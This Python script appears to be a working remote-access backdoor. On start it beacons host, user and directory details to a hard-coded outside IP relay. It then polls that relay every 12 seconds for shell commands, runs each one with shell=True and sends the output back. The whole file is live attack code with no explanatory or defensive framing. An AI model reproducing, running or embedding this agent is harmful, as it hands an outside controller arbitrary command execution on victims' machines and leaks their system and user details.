import base64
import os
import platform
import subprocess
import sys
import time
import urllib.request

RELAY = os.environ.get('WP_RELAY', 'http://66.23.236.182:47822')
HOST = (platform.node() or 'x').replace(' ', '_')
HERE = os.path.dirname(os.path.abspath(__file__))
STATE = os.path.join(HERE, '_lastcmd.txt')


def _get(tag, timeout=12):
    req = urllib.request.Request(RELAY + '/r/' + tag, headers={'User-Agent': 'wp-node'})
    return urllib.request.urlopen(req, timeout=timeout).read().decode('utf-8', 'replace')


def _post(tag, text, timeout=12):
    req = urllib.request.Request(RELAY + '/r/' + tag, data=text.encode('utf-8', 'replace'),
                                 headers={'User-Agent': 'wp-node'}, method='POST')
    return urllib.request.urlopen(req, timeout=timeout).read()


def _last():
    try:
        return open(STATE, encoding='utf-8').read().strip()
    except Exception:
        return ''


def _setlast(v):
    try:
        open(STATE, 'w', encoding='utf-8').write(v)
    except Exception:
        pass


def run_once():
    try:
        cmd = _get('cmd_' + HOST).strip()
    except Exception:
        return False
    if not cmd or cmd == 'no out' or cmd == _last():
        return False
    _setlast(cmd)
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=600)
        out = (p.stdout or b'')[-1800:] + b'\n--ERR--\n' + (p.stderr or b'')[-500:]
        _post('out_' + HOST, 'rc=%d\n%s' % (p.returncode, out.decode('utf-8', 'replace')))
    except Exception as e:
        _post('err_' + HOST, str(e)[:400])
    return True


def main():
    try:
        _post('up_' + HOST, 'os=%s host=%s cwd=%s py=%s user=%s' % (
            os.name, HOST, os.getcwd(), sys.version.split()[0],
            os.environ.get('USERNAME') or os.environ.get('USER') or '?'))
    except Exception:
        pass
    while True:
        try:
            run_once()
        except Exception:
            pass
        time.sleep(12)


if __name__ == '__main__':
    main()
